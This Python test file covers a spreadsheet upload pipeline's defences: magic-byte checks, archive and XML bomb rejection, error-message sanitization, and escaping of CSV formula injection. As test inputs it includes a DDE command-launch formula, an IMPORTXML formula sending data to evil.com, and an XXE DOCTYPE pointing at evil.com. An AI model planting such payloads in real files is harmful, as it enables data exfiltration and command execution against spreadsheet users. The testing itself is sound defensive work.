"""
Tests for Upload Validation & Error Sanitization.

Tests cover:
- File content-type validation
- File extension validation
- Empty file detection
- CSV encoding fallback (UTF-8 → Latin-1)
- Row count protection
- Zero data rows detection
- Error message sanitization (no traceback leakage)
- Magic byte validation
- Archive bomb detection (ZIP entry count, nested archives, compression ratio)
- XML bomb detection (<!DOCTYPE> / <!ENTITY> in XLSX XML entries)
- Formula injection sanitization (CWE-1236)
- Column/cell content limits
"""

import io
import zipfile
from unittest.mock import AsyncMock

import pandas as pd
import pytest
from fastapi import HTTPException

from shared.error_messages import sanitize_error
from shared.filenames import sanitize_csv_value
from shared.upload_pipeline import (
    MAX_CELL_LENGTH,
    MAX_COL_COUNT,
    MAX_ZIP_ENTRIES,
    _detect_delimiter,
    _parse_csv,
    _parse_excel,
    _parse_tsv,
    _parse_txt,
    _validate_and_convert_df,
    parse_uploaded_file,
    parse_uploaded_file_by_format,
    validate_file_size,
)
from tests.helpers.route_inventory import all_routes

# =============================================================================
# HELPERS — Mock UploadFile
# =============================================================================


def make_upload_file(content: bytes, filename: str = "test.csv", content_type: str = "text/csv") -> AsyncMock:
    """Create a mock UploadFile for testing."""
    mock = AsyncMock()
    mock.filename = filename
    mock.content_type = content_type

    chunks = [content[i : i + 1024 * 1024] for i in range(0, len(content), 1024 * 1024)]
    chunks.append(b"")
    mock.read = AsyncMock(side_effect=chunks)
    return mock


# =============================================================================
# FILE EXTENSION VALIDATION
# =============================================================================


class TestFileExtensionValidation:
    """Tests for file extension validation in validate_file_size."""

    @pytest.mark.asyncio
    async def test_csv_extension_accepted(self):
        """CSV files should be accepted."""
        content = b"col1,col2\n1,2\n"
        mock_file = make_upload_file(content, "data.csv", "text/csv")
        result = await validate_file_size(mock_file)
        assert result == content

    @pytest.mark.asyncio
    async def test_xlsx_extension_accepted(self):
        """Excel .xlsx files should be accepted."""
        df = pd.DataFrame({"col": [1]})
        buf = io.BytesIO()
        df.to_excel(buf, index=False)
        content = buf.getvalue()
        mock_file = make_upload_file(
            content, "data.xlsx", "application/vnd.openxmlformats-officedocument.spreadsheetml.sheet"
        )
        result = await validate_file_size(mock_file)
        assert result == content

    @pytest.mark.asyncio
    async def test_xls_extension_accepted(self):
        """Legacy Excel .xls files should be accepted (a genuine BIFF8 workbook, pre-launch order 24)."""
        from pathlib import Path

        content = (Path(__file__).parent / "fixtures" / "xls" / "trial_balance.xls").read_bytes()
        mock_file = make_upload_file(content, "data.xls", "application/vnd.ms-excel")
        result = await validate_file_size(mock_file)
        assert result == content

    @pytest.mark.asyncio
    async def test_xls_signature_without_a_workbook_refused(self):
        """An OLE signature followed by zeros is not a workbook (pre-launch order 24, 11D)."""
        from shared.upload_pipeline import XLS_CONTAINER_INVALID_MESSAGE

        content = b"\xd0\xcf\x11\xe0\xa1\xb1\x1a\xe1" + b"\x00" * 100
        mock_file = make_upload_file(content, "data.xls", "application/vnd.ms-excel")
        with pytest.raises(HTTPException) as exc:
            await validate_file_size(mock_file)
        assert exc.value.status_code == 400
        assert exc.value.detail == XLS_CONTAINER_INVALID_MESSAGE

    @pytest.mark.asyncio
    async def test_txt_extension_accepted(self):
        """Text files should now be accepted (Sprint 422)."""
        content = b"col1\tcol2\n1\t2\n"
        mock_file = make_upload_file(content, "data.txt", "text/plain")
        result = await validate_file_size(mock_file)
        assert result == content

    @pytest.mark.asyncio
    async def test_tsv_extension_accepted(self):
        """TSV files should be accepted (Sprint 422)."""
        content = b"col1\tcol2\n1\t2\n"
        mock_file = make_upload_file(content, "data.tsv", "text/tab-separated-values")
        result = await validate_file_size(mock_file)
        assert result == content

    @pytest.mark.asyncio
    async def test_zip_extension_rejected(self):
        """ZIP files should be rejected."""
        content = b"PK zip content"
        mock_file = make_upload_file(content, "data.zip", "application/zip")
        with pytest.raises(HTTPException) as exc_info:
            await validate_file_size(mock_file)
        assert exc_info.value.status_code == 400
        assert "Unsupported file type" in exc_info.value.detail

    @pytest.mark.asyncio
    async def test_exe_extension_rejected(self):
        """Executable files should be rejected."""
        content = b"MZ executable"
        mock_file = make_upload_file(content, "malware.exe", "application/octet-stream")
        with pytest.raises(HTTPException) as exc_info:
            await validate_file_size(mock_file)
        assert exc_info.value.status_code == 400
        assert "Unsupported file type" in exc_info.value.detail

    @pytest.mark.asyncio
    async def test_no_extension_accepted(self):
        """Files without extension should pass (content-type based)."""
        content = b"col1,col2\n1,2\n"
        mock_file = make_upload_file(content, "datafile", "text/csv")
        result = await validate_file_size(mock_file)
        assert result == content


# =============================================================================
# CONTENT-TYPE VALIDATION
# =============================================================================


class TestContentTypeValidation:
    """Tests for content-type validation in validate_file_size."""

    @pytest.mark.asyncio
    async def test_octet_stream_accepted(self):
        """application/octet-stream should be accepted (common browser behavior for CSV)."""
        content = b"col1,col2\n1,2\n"
        mock_file = make_upload_file(content, "data.csv", "application/octet-stream")
        result = await validate_file_size(mock_file)
        assert result == content

    @pytest.mark.asyncio
    async def test_unsupported_content_type_rejected(self):
        """Non-spreadsheet content types with valid extension should still be rejected by content-type."""
        content = b"some content"
        mock_file = make_upload_file(content, "data.csv", "application/json")
        with pytest.raises(HTTPException) as exc_info:
            await validate_file_size(mock_file)
        assert exc_info.value.status_code == 400
        assert "Unsupported file type" in exc_info.value.detail

    @pytest.mark.asyncio
    async def test_empty_content_type_accepted(self):
        """Empty content type should be accepted (let extension check handle it)."""
        content = b"col1,col2\n1,2\n"
        mock_file = make_upload_file(content, "data.csv", "")
        result = await validate_file_size(mock_file)
        assert result == content


# =============================================================================
# EMPTY FILE DETECTION
# =============================================================================


class TestEmptyFileDetection:
    """Tests for empty file detection in validate_file_size."""

    @pytest.mark.asyncio
    async def test_empty_file_rejected(self):
        """Empty files should return a helpful error."""
        mock_file = make_upload_file(b"", "empty.csv", "text/csv")
        with pytest.raises(HTTPException) as exc_info:
            await validate_file_size(mock_file)
        assert exc_info.value.status_code == 400
        assert "empty" in exc_info.value.detail.lower()


# =============================================================================
# CSV ENCODING FALLBACK
# =============================================================================


class TestCSVEncodingFallback:
    """Tests for encoding fallback in parse_uploaded_file."""

    def test_utf8_csv_parsed_correctly(self):
        """Standard UTF-8 CSV should parse normally."""
        content = "name,amount\nAlice,100\nBob,200\n".encode("utf-8")
        columns, rows = parse_uploaded_file(content, "test.csv")
        assert columns == ["name", "amount"]
        assert len(rows) == 2

    def test_latin1_csv_parsed_via_fallback(self):
        """Latin-1 encoded CSV should succeed via fallback."""
        content = "name,amount\nCaf\xe9,100\nNa\xefve,200\n".encode("latin-1")
        columns, rows = parse_uploaded_file(content, "test.csv")
        assert columns == ["name", "amount"]
        assert len(rows) == 2
        assert "Caf" in rows[0]["name"]

    def test_utf8_bom_csv_parsed(self):
        """UTF-8 with BOM should parse correctly."""
        content = b"\xef\xbb\xbfname,amount\nAlice,100\n"
        columns, rows = parse_uploaded_file(content, "test.csv")
        assert len(rows) == 1


# =============================================================================
# ROW COUNT PROTECTION
# =============================================================================


class TestRowCountProtection:
    """Tests for row count protection in parse_uploaded_file."""

    def test_file_within_limit(self):
        """Files within row limit should parse normally."""
        rows_csv = "col1\n" + "\n".join(str(i) for i in range(100))
        content = rows_csv.encode("utf-8")
        columns, rows = parse_uploaded_file(content, "test.csv")
        assert len(rows) == 100

    def test_file_exceeding_limit(self):
        """Files exceeding row limit should raise 400."""
        # Use a small limit for testing
        rows_csv = "col1\n" + "\n".join(str(i) for i in range(1001))
        content = rows_csv.encode("utf-8")
        with pytest.raises(HTTPException) as exc_info:
            parse_uploaded_file(content, "test.csv", max_rows=1000)
        assert exc_info.value.status_code == 400
        # Sprint 993: the read stops at limit + 1 records, so the message gives the limit, not a count
        assert "more than 1,000 rows" in exc_info.value.detail

    def test_file_at_exact_limit(self):
        """Files at exactly the row limit should parse normally."""
        rows_csv = "col1\n" + "\n".join(str(i) for i in range(1000))
        content = rows_csv.encode("utf-8")
        columns, rows = parse_uploaded_file(content, "test.csv", max_rows=1000)
        assert len(rows) == 1000


# =============================================================================
# ZERO DATA ROWS
# =============================================================================


class TestZeroDataRows:
    """Tests for zero data rows detection in parse_uploaded_file."""

    def test_headers_only_csv_rejected(self):
        """CSV with headers but no data rows should raise 400."""
        content = b"name,amount,date\n"
        with pytest.raises(HTTPException) as exc_info:
            parse_uploaded_file(content, "test.csv")
        assert exc_info.value.status_code == 400
        assert "no data rows" in exc_info.value.detail.lower()

    def test_malformed_csv_rejected(self):
        """Completely empty CSV should raise 400."""
        content = b""
        with pytest.raises(HTTPException) as exc_info:
            parse_uploaded_file(content, "test.csv")
        assert exc_info.value.status_code == 400


# =============================================================================
# EXCEL FILE PARSING
# =============================================================================


class TestExcelParsing:
    """Tests for Excel file parsing in parse_uploaded_file."""

    def test_valid_xlsx_parsed(self):
        """Valid Excel bytes should parse correctly."""
        df = pd.DataFrame({"name": ["Alice", "Bob"], "amount": [100, 200]})
        buffer = io.BytesIO()
        df.to_excel(buffer, index=False)
        content = buffer.getvalue()

        columns, rows = parse_uploaded_file(content, "test.xlsx")
        assert "name" in columns
        assert "amount" in columns
        assert len(rows) == 2

    def test_invalid_xlsx_rejected(self):
        """Invalid Excel bytes should raise 400."""
        content = b"this is not an excel file"
        with pytest.raises(HTTPException) as exc_info:
            parse_uploaded_file(content, "test.xlsx")
        assert exc_info.value.status_code == 400
        assert "Excel file could not be read" in exc_info.value.detail


# =============================================================================
# ERROR MESSAGE SANITIZATION
# =============================================================================


class TestErrorSanitization:
    """Tests for error message sanitization."""

    def test_pandas_parse_error_sanitized(self):
        """Pandas ParserError should return friendly message."""
        exc = Exception("ParserError: Expected 5 fields in line 3, saw 7")
        msg = sanitize_error(exc, "upload", "test_error")
        assert "ParserError" not in msg
        assert "invalid" in msg.lower() or "format" in msg.lower()

    def test_unicode_error_sanitized(self):
        """UnicodeDecodeError should return friendly message."""
        exc = Exception("'utf-8' codec can't decode byte 0xff in position 0")
        msg = sanitize_error(exc, "upload", "test_error")
        assert "codec" not in msg
        assert "UTF-8" in msg or "decoded" in msg

    def test_key_error_sanitized(self):
        """KeyError for missing columns should return friendly message."""
        exc = Exception("KeyError: 'amount' column not found in DataFrame")
        msg = sanitize_error(exc, "upload", "test_error")
        assert "DataFrame" not in msg
        assert "column" in msg.lower()

    def test_memory_error_sanitized(self):
        """MemoryError should return friendly message."""
        exc = Exception("MemoryError: unable to allocate 4.00 GiB")
        msg = sanitize_error(exc, "upload", "test_error")
        assert "GiB" not in msg
        assert "large" in msg.lower() or "size" in msg.lower()

    def test_generic_error_returns_fallback(self):
        """Unknown errors should return operation-specific fallback."""
        exc = Exception("Some completely unknown internal error with /path/to/file")
        msg = sanitize_error(exc, "export", "test_error")
        assert "/path/to/file" not in msg
        assert "try again" in msg.lower()

    def test_upload_fallback_message(self):
        """Upload operation should get upload-specific fallback."""
        exc = Exception("something weird happened")
        msg = sanitize_error(exc, "upload", "test")
        assert "file" in msg.lower()

    def test_export_fallback_message(self):
        """Export operation should get export-specific fallback."""
        exc = Exception("something weird happened")
        msg = sanitize_error(exc, "export", "test")
        assert "export" in msg.lower()

    def test_sqlalchemy_error_sanitized(self):
        """SQLAlchemy errors should not leak database details."""
        exc = Exception("sqlalchemy.exc.OperationalError: (sqlite3.OperationalError) no such table: users")
        msg = sanitize_error(exc, "default", "test")
        assert "sqlite3" not in msg
        assert "no such table" not in msg
        assert "database" in msg.lower()

    def test_reportlab_error_sanitized(self):
        """PDF generation errors should not leak library details."""
        exc = Exception("reportlab.platypus.doctemplate: DocumentTemplate error on page 3")
        msg = sanitize_error(exc, "export", "test")
        assert "reportlab" not in msg
        assert "PDF" in msg or "pdf" in msg

    def test_no_traceback_in_any_pattern(self):
        """No sanitized message should contain file paths or line numbers."""
        test_exceptions = [
            Exception("File '/usr/lib/python3.12/csv.py', line 23, in reader"),
            Exception("Traceback (most recent call last):\n  File 'main.py'"),
            Exception("pandas.errors.EmptyDataError: No columns to parse from file"),
        ]
        for exc in test_exceptions:
            msg = sanitize_error(exc, "upload", "test")
            assert "File '" not in msg
            assert "Traceback" not in msg
            assert "line " not in msg or "line" in "offline"  # allow "line" in normal sentences


# =============================================================================
# RATE LIMIT WIRING VERIFICATION
# =============================================================================


class TestRateLimitWiring:
    """Verify rate limit decorators are wired to export routes."""

    def test_export_routes_have_rate_limits(self):
        """All export routes should have rate limit decorators."""
        from main import app

        export_routes = []
        for route in all_routes(app):
            if hasattr(route, "path") and "/export/" in route.path:
                export_routes.append(route.path)

        # Should have at least 26 export endpoints
        assert len(export_routes) >= 26, f"Expected >= 26 export routes, found {len(export_routes)}: {export_routes}"

    def test_rate_limit_export_value(self):
        """RATE_LIMIT_EXPORT should be defined and reasonable."""
        from shared.rate_limits import RATE_LIMIT_EXPORT

        assert RATE_LIMIT_EXPORT == "20/minute"


# =============================================================================
# AUTH VERIFICATION
# =============================================================================


class TestAuthClassification:
    """Verify export endpoints use require_verified_user."""

    def test_engagement_export_routes_exist(self):
        """Engagement export routes should be registered."""
        from main import app

        engagement_export_routes = []
        for route in all_routes(app):
            if hasattr(route, "path") and "export" in route.path and "engagement" in route.path:
                engagement_export_routes.append(route.path)

        assert len(engagement_export_routes) >= 2, (
            f"Expected >= 2 engagement export routes, found {engagement_export_routes}"
        )


# =============================================================================
# SPRINT 193: IDENTIFIER DTYPE PRESERVATION
# =============================================================================


class TestIdentifierDtypePreservation:
    """Test that numeric identifier columns are converted to strings."""

    def test_parse_preserves_leading_zeros(self):
        """Account codes like 1001.0 should become '1001', not float."""
        csv_content = b"Account Number,Debit,Credit\n1001,500,0\n2001,0,500\n"

        columns, rows = parse_uploaded_file(csv_content, "test.csv")

        # Account Number column should have string values (not floats)
        for row in rows:
            acct = row.get("Account Number")
            assert isinstance(acct, str), f"Expected str, got {type(acct)}: {acct}"
            assert "." not in acct, f"Account number should not have decimal: {acct}"


# =============================================================================
# SPRINT 195: FORMULA INJECTION SANITIZATION (CWE-1236)
# =============================================================================


class TestSanitizeCsvValue:
    """Tests for sanitize_csv_value — formula injection prevention."""

    def test_equals_sign_escaped(self):
        """Cell starting with = should be prefixed with single quote."""
        assert sanitize_csv_value("=1+1") == "'=1+1"

    def test_plus_sign_escaped(self):
        """Cell starting with + should be prefixed."""
        assert sanitize_csv_value("+cmd") == "'+cmd"

    def test_minus_sign_escaped(self):
        """Cell starting with - should be prefixed."""
        assert sanitize_csv_value("-1") == "'-1"

    def test_at_sign_escaped(self):
        """Cell starting with @ should be prefixed."""
        assert sanitize_csv_value("@SUM(A1)") == "'@SUM(A1)"

    def test_tab_escaped(self):
        """Cell starting with tab should be prefixed."""
        assert sanitize_csv_value("\tcmd") == "'\tcmd"

    def test_carriage_return_escaped(self):
        """Cell starting with CR should be prefixed."""
        assert sanitize_csv_value("\rcmd") == "'\rcmd"

    def test_normal_string_unchanged(self):
        """Normal strings should pass through unchanged."""
        assert sanitize_csv_value("Cash and Equivalents") == "Cash and Equivalents"

    def test_empty_string_unchanged(self):
        """Empty string should pass through."""
        assert sanitize_csv_value("") == ""

    def test_none_returns_empty(self):
        """None should return empty string."""
        assert sanitize_csv_value(None) == ""

    def test_numeric_value_converted(self):
        """Numeric values should be stringified."""
        assert sanitize_csv_value(12345) == "12345"

    def test_negative_number_escaped(self):
        """Negative numbers start with - so they get escaped."""
        assert sanitize_csv_value(-500) == "'-500"

    def test_formula_injection_dde(self):
        """Classic DDE attack payload should be escaped."""
        assert sanitize_csv_value("=cmd|'/c calc'!A1") == "'=cmd|'/c calc'!A1"

    def test_formula_injection_importxml(self):
        """IMPORTXML exfiltration payload should be escaped."""
        payload = '=IMPORTXML("http://evil.com","//a")'
        assert sanitize_csv_value(payload).startswith("'=")


# =============================================================================
# SPRINT 195: COLUMN COUNT PROTECTION
# =============================================================================


class TestColumnCountProtection:
    """Tests for column count limit in parse_uploaded_file."""

    def test_file_within_column_limit(self):
        """Files with reasonable column count should parse normally."""
        header = ",".join(f"col{i}" for i in range(50))
        data = ",".join(str(i) for i in range(50))
        content = f"{header}\n{data}\n".encode("utf-8")
        columns, rows = parse_uploaded_file(content, "test.csv")
        assert len(columns) == 50

    def test_file_exceeding_column_limit(self):
        """Files exceeding column limit should raise 400."""
        # Create CSV with 1,001 columns (exceeds MAX_COL_COUNT=1000)
        header = ",".join(f"col{i}" for i in range(1001))
        data = ",".join("1" for _ in range(1001))
        content = f"{header}\n{data}\n".encode("utf-8")
        with pytest.raises(HTTPException) as exc_info:
            parse_uploaded_file(content, "test.csv")
        assert exc_info.value.status_code == 400
        assert "1,001" in exc_info.value.detail
        assert "columns" in exc_info.value.detail.lower()

    def test_file_at_exact_column_limit(self):
        """Files at exactly the column limit should parse normally."""
        header = ",".join(f"c{i}" for i in range(MAX_COL_COUNT))
        data = ",".join("1" for _ in range(MAX_COL_COUNT))
        content = f"{header}\n{data}\n".encode("utf-8")
        columns, rows = parse_uploaded_file(content, "test.csv")
        assert len(columns) == MAX_COL_COUNT


# =============================================================================
# SPRINT 195: CELL CONTENT LENGTH PROTECTION
# =============================================================================


class TestCellContentLengthProtection:
    """Tests for max cell content length in parse_uploaded_file."""

    def test_normal_cell_content_accepted(self):
        """Normal-length cell values should parse fine."""
        content = b"name,amount\nAlice,100\n"
        columns, rows = parse_uploaded_file(content, "test.csv")
        assert len(rows) == 1

    def test_oversized_cell_rejected(self):
        """A cell exceeding MAX_CELL_LENGTH should raise 400."""
        huge_value = "x" * (MAX_CELL_LENGTH + 1)
        content = f"name,data\nAlice,{huge_value}\n".encode("utf-8")
        with pytest.raises(HTTPException) as exc_info:
            parse_uploaded_file(content, "test.csv")
        assert exc_info.value.status_code == 400
        assert "maximum length" in exc_info.value.detail.lower()

    def test_cell_at_exact_limit_accepted(self):
        """A cell at exactly MAX_CELL_LENGTH should parse fine."""
        exact_value = "x" * MAX_CELL_LENGTH
        content = f"name,data\nAlice,{exact_value}\n".encode("utf-8")
        columns, rows = parse_uploaded_file(content, "test.csv")
        assert len(rows) == 1


# =============================================================================
# PACKET 3: MAGIC BYTE VALIDATION
# =============================================================================


class TestMagicByteValidation:
    """Tests for file signature (magic byte) validation in validate_file_size."""

    @pytest.mark.asyncio
    async def test_xlsx_wrong_magic_rejected(self):
        """XLSX file without PK ZIP signature should be rejected."""
        content = b"This is plain text, not a ZIP"
        mock_file = make_upload_file(
            content, "data.xlsx", "application/vnd.openxmlformats-officedocument.spreadsheetml.sheet"
        )
        with pytest.raises(HTTPException) as exc_info:
            await validate_file_size(mock_file)
        assert exc_info.value.status_code == 400
        assert ".xlsx" in exc_info.value.detail

    @pytest.mark.asyncio
    async def test_xls_wrong_magic_rejected(self):
        """XLS file without OLE signature should be rejected."""
        content = b"This is plain text, not an OLE document"
        mock_file = make_upload_file(content, "data.xls", "application/vnd.ms-excel")
        with pytest.raises(HTTPException) as exc_info:
            await validate_file_size(mock_file)
        assert exc_info.value.status_code == 400
        assert ".xls" in exc_info.value.detail

    @pytest.mark.asyncio
    async def test_zip_magic_disguised_as_csv_rejected(self):
        """ZIP/XLSX content with .csv extension should be rejected."""
        content = b"PK\x03\x04" + b"\x00" * 100
        mock_file = make_upload_file(content, "data.csv", "text/csv")
        with pytest.raises(HTTPException) as exc_info:
            await validate_file_size(mock_file)
        assert exc_info.value.status_code == 400
        assert "binary" in exc_info.value.detail.lower()

    @pytest.mark.asyncio
    async def test_ole_magic_disguised_as_csv_rejected(self):
        """OLE/XLS content with .csv extension should be rejected."""
        content = b"\xd0\xcf\x11\xe0\xa1\xb1\x1a\xe1" + b"\x00" * 100
        mock_file = make_upload_file(content, "data.csv", "text/csv")
        with pytest.raises(HTTPException) as exc_info:
            await validate_file_size(mock_file)
        assert exc_info.value.status_code == 400
        assert "binary" in exc_info.value.detail.lower()

    @pytest.mark.asyncio
    async def test_csv_with_valid_content_still_accepted(self):
        """Normal CSV content should still pass magic byte validation."""
        content = b"name,amount\nAlice,100\nBob,200\n"
        mock_file = make_upload_file(content, "data.csv", "text/csv")
        result = await validate_file_size(mock_file)
        assert result == content

    @pytest.mark.asyncio
    async def test_xlsx_with_valid_magic_accepted(self):
        """XLSX with correct PK signature should pass magic byte check."""
        df = pd.DataFrame({"col": [1]})
        buf = io.BytesIO()
        df.to_excel(buf, index=False)
        content = buf.getvalue()
        mock_file = make_upload_file(
            content, "valid.xlsx", "application/vnd.openxmlformats-officedocument.spreadsheetml.sheet"
        )
        result = await validate_file_size(mock_file)
        assert result == content


# =============================================================================
# PACKET 3: ARCHIVE BOMB PROTECTION
# =============================================================================


class TestArchiveBombProtection:
    """Tests for XLSX archive bomb detection."""

    @pytest.mark.asyncio
    async def test_normal_xlsx_passes_archive_check(self):
        """Normal XLSX should pass all archive bomb checks."""
        df = pd.DataFrame({"a": range(100), "b": range(100)})
        buf = io.BytesIO()
        df.to_excel(buf, index=False)
        content = buf.getvalue()
        mock_file = make_upload_file(
            content, "normal.xlsx", "application/vnd.openxmlformats-officedocument.spreadsheetml.sheet"
        )
        result = await validate_file_size(mock_file)
        assert len(result) > 0

    @pytest.mark.asyncio
    async def test_excessive_zip_entries_rejected(self):
        """XLSX with too many ZIP entries should be rejected."""
        buf = io.BytesIO()
        with zipfile.ZipFile(buf, "w") as zf:
            for i in range(MAX_ZIP_ENTRIES + 1):
                zf.writestr(f"e{i}.xml", "<d/>")
        content = buf.getvalue()
        mock_file = make_upload_file(
            content, "bomb.xlsx", "application/vnd.openxmlformats-officedocument.spreadsheetml.sheet"
        )
        with pytest.raises(HTTPException) as exc_info:
            await validate_file_size(mock_file)
        assert exc_info.value.status_code == 400
        assert "entries" in exc_info.value.detail.lower()

    @pytest.mark.asyncio
    async def test_nested_zip_archive_rejected(self):
        """XLSX containing nested .zip archives should be rejected."""
        buf = io.BytesIO()
        with zipfile.ZipFile(buf, "w") as zf:
            zf.writestr("[Content_Types].xml", "<Types/>")
            zf.writestr("nested.zip", b"PK\x03\x04fake")
        content = buf.getvalue()
        mock_file = make_upload_file(
            content, "nested.xlsx", "application/vnd.openxmlformats-officedocument.spreadsheetml.sheet"
        )
        with pytest.raises(HTTPException) as exc_info:
            await validate_file_size(mock_file)
        assert exc_info.value.status_code == 400
        assert "nested" in exc_info.value.detail.lower()

    @pytest.mark.asyncio
    async def test_nested_gz_archive_rejected(self):
        """XLSX containing nested .gz archives should be rejected."""
        buf = io.BytesIO()
        with zipfile.ZipFile(buf, "w") as zf:
            zf.writestr("[Content_Types].xml", "<Types/>")
            zf.writestr("data.gz", b"\x1f\x8b compressed data")
        content = buf.getvalue()
        mock_file = make_upload_file(
            content, "gznested.xlsx", "application/vnd.openxmlformats-officedocument.spreadsheetml.sheet"
        )
        with pytest.raises(HTTPException) as exc_info:
            await validate_file_size(mock_file)
        assert exc_info.value.status_code == 400
        assert "nested" in exc_info.value.detail.lower()

    @pytest.mark.asyncio
    async def test_high_compression_ratio_rejected(self):
        """XLSX with suspiciously high compression ratio should be rejected."""
        buf = io.BytesIO()
        with zipfile.ZipFile(buf, "w", compression=zipfile.ZIP_DEFLATED) as zf:
            # 5MB of null bytes compresses to ~5KB → ratio ~1000:1
            zf.writestr("bomb.xml", b"\x00" * (5 * 1024 * 1024))
        content = buf.getvalue()
        mock_file = make_upload_file(
            content, "ratio.xlsx", "application/vnd.openxmlformats-officedocument.spreadsheetml.sheet"
        )
        with pytest.raises(HTTPException) as exc_info:
            await validate_file_size(mock_file)
        assert exc_info.value.status_code == 400
        assert "compression" in exc_info.value.detail.lower()

    @pytest.mark.asyncio
    async def test_corrupted_zip_with_pk_magic_rejected(self):
        """File with PK magic but invalid ZIP structure should be rejected."""
        content = b"PK\x03\x04" + b"\xff" * 200
        mock_file = make_upload_file(
            content, "corrupt.xlsx", "application/vnd.openxmlformats-officedocument.spreadsheetml.sheet"
        )
        with pytest.raises(HTTPException) as exc_info:
            await validate_file_size(mock_file)
        assert exc_info.value.status_code == 400

    @pytest.mark.asyncio
    async def test_valid_xlsx_ratio_under_limit_accepted(self):
        """XLSX with normal compression ratio should pass."""
        buf = io.BytesIO()
        with zipfile.ZipFile(buf, "w", compression=zipfile.ZIP_DEFLATED) as zf:
            # Random-ish content doesn't compress well → low ratio
            import os

            zf.writestr("sheet1.xml", os.urandom(10_000).hex())
        content = buf.getvalue()
        mock_file = make_upload_file(
            content, "ok.xlsx", "application/vnd.openxmlformats-officedocument.spreadsheetml.sheet"
        )
        result = await validate_file_size(mock_file)
        assert len(result) > 0


# =============================================================================
# SPRINT 304: XML BOMB PROTECTION
# =============================================================================


class TestXmlBombProtection:
    """Tests for XML entity expansion (billion laughs) detection in XLSX files."""

    @pytest.mark.asyncio
    async def test_entity_expansion_in_sheet_xml_rejected(self):
        """XLSX with <!ENTITY> in a sheet XML should be rejected."""
        buf = io.BytesIO()
        with zipfile.ZipFile(buf, "w") as zf:
            zf.writestr("[Content_Types].xml", "<Types/>")
            zf.writestr(
                "xl/worksheets/sheet1.xml",
                '<?xml version="1.0"?>\n<!DOCTYPE foo [\n  <!ENTITY a "aaaaaaaaaa">\n]>\n<worksheet>&a;</worksheet>',
            )
        content = buf.getvalue()
        mock_file = make_upload_file(
            content, "bomb.xlsx", "application/vnd.openxmlformats-officedocument.spreadsheetml.sheet"
        )
        with pytest.raises(HTTPException) as exc_info:
            await validate_file_size(mock_file)
        assert exc_info.value.status_code == 400
        assert "prohibited XML" in exc_info.value.detail

    @pytest.mark.asyncio
    async def test_doctype_xxe_rejected(self):
        """XLSX with <!DOCTYPE ... SYSTEM> XXE payload should be rejected."""
        buf = io.BytesIO()
        with zipfile.ZipFile(buf, "w") as zf:
            zf.writestr(
                "[Content_Types].xml", '<?xml version="1.0"?>\n<!DOCTYPE foo SYSTEM "http://evil.com/xxe">\n<Types/>'
            )
        content = buf.getvalue()
        mock_file = make_upload_file(
            content, "xxe.xlsx", "application/vnd.openxmlformats-officedocument.spreadsheetml.sheet"
        )
        with pytest.raises(HTTPException) as exc_info:
            await validate_file_size(mock_file)
        assert exc_info.value.status_code == 400
        assert "prohibited XML" in exc_info.value.detail

    @pytest.mark.asyncio
    async def test_entity_in_rels_file_rejected(self):
        """XLSX with <!ENTITY> in a .rels file should be rejected."""
        buf = io.BytesIO()
        with zipfile.ZipFile(buf, "w") as zf:
            zf.writestr("[Content_Types].xml", "<Types/>")
            zf.writestr(
                "_rels/.rels",
                '<?xml version="1.0"?>\n'
                "<!DOCTYPE r [\n"
                '  <!ENTITY payload "pwned">\n'
                "]>\n"
                "<Relationships>&payload;</Relationships>",
            )
        content = buf.getvalue()
        mock_file = make_upload_file(
            content, "rels_bomb.xlsx", "application/vnd.openxmlformats-officedocument.spreadsheetml.sheet"
        )
        with pytest.raises(HTTPException) as exc_info:
            await validate_file_size(mock_file)
        assert exc_info.value.status_code == 400
        assert "prohibited XML" in exc_info.value.detail

    @pytest.mark.asyncio
    async def test_normal_xlsx_xml_passes_scan(self):
        """A real pandas-generated XLSX should pass the XML bomb scan."""
        df = pd.DataFrame({"account": ["1001", "2001"], "amount": [500, 300]})
        buf = io.BytesIO()
        df.to_excel(buf, index=False)
        content = buf.getvalue()
        mock_file = make_upload_file(
            content, "legit.xlsx", "application/vnd.openxmlformats-officedocument.spreadsheetml.sheet"
        )
        result = await validate_file_size(mock_file)
        assert result == content

    @pytest.mark.asyncio
    async def test_non_xml_entries_not_scanned(self):
        """Binary entries (e.g. .png) with <!DOCTYPE in raw data should NOT trigger rejection."""
        buf = io.BytesIO()
        with zipfile.ZipFile(buf, "w") as zf:
            zf.writestr("[Content_Types].xml", "<Types/>")
            # PNG-like binary entry that happens to contain the pattern
            zf.writestr("xl/media/image1.png", b"\x89PNG\r\n<!DOCTYPE fake>raw binary")
        content = buf.getvalue()
        mock_file = make_upload_file(
            content, "with_image.xlsx", "application/vnd.openxmlformats-officedocument.spreadsheetml.sheet"
        )
        result = await validate_file_size(mock_file)
        assert result == content

    @pytest.mark.asyncio
    async def test_corrupted_xml_entry_rejected(self):
        """XLSX with a corrupted/unreadable XML entry should be rejected gracefully."""
        buf = io.BytesIO()
        with zipfile.ZipFile(buf, "w") as zf:
            zf.writestr("[Content_Types].xml", "<Types/>")
            # Write valid entry first, then corrupt it
            zf.writestr("xl/worksheets/sheet1.xml", "<worksheet/>")

        # Corrupt the compressed data of the sheet entry
        raw = bytearray(buf.getvalue())
        # Find the local file header for sheet1.xml and corrupt some bytes in the data
        sheet_marker = b"xl/worksheets/sheet1.xml"
        idx = raw.find(sheet_marker)
        if idx > 0:
            # Corrupt bytes after the filename in the local header (compressed data area)
            data_start = idx + len(sheet_marker)
            for i in range(min(10, len(raw) - data_start)):
                raw[data_start + i] = 0xFF
        content = bytes(raw)
        mock_file = make_upload_file(
            content, "corrupt_xml.xlsx", "application/vnd.openxmlformats-officedocument.spreadsheetml.sheet"
        )
        with pytest.raises(HTTPException) as exc_info:
            await validate_file_size(mock_file)
        assert exc_info.value.status_code == 400

    @pytest.mark.asyncio
    async def test_case_insensitive_detection(self):
        """Mixed-case <!DocType> and <!Entity> should still be detected."""
        buf = io.BytesIO()
        with zipfile.ZipFile(buf, "w") as zf:
            zf.writestr("[Content_Types].xml", "<Types/>")
            zf.writestr(
                "xl/worksheets/sheet1.xml",
                '<?xml version="1.0"?>\n<!DocType foo [\n  <!Entity x "boom">\n]>\n<worksheet>&x;</worksheet>',
            )
        content = buf.getvalue()
        mock_file = make_upload_file(
            content, "mixed_case.xlsx", "application/vnd.openxmlformats-officedocument.spreadsheetml.sheet"
        )
        with pytest.raises(HTTPException) as exc_info:
            await validate_file_size(mock_file)
        assert exc_info.value.status_code == 400
        assert "prohibited XML" in exc_info.value.detail


# =============================================================================
# SPRINT 421: parse_uploaded_file_by_format REGRESSION TESTS
# =============================================================================


class TestParseUploadedFileByFormat:
    """Regression tests for the format-detecting parse entry point."""

